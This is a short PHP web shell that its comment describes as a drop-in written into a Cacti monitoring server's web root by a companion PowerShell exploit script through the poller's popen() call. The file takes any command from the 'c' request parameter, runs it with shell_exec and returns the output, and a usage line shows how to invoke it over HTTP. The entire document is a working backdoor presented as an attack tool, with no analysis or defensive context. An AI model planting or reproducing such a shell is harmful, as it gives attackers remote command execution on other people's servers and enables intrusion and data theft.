<?php
/*
 * 4http2shell drop-in
 * Written into the Cacti webroot by 4http2shell.ps1 over the poller's popen().
 * Usage: http://host/cacti/<name>.php?c=id
 */
header('Content-Type: text/plain; charset=utf-8');
$c = isset($_REQUEST['c']) && $_REQUEST['c'] !== '' ? $_REQUEST['c'] : 'id';
echo shell_exec($c . ' 2>&1');
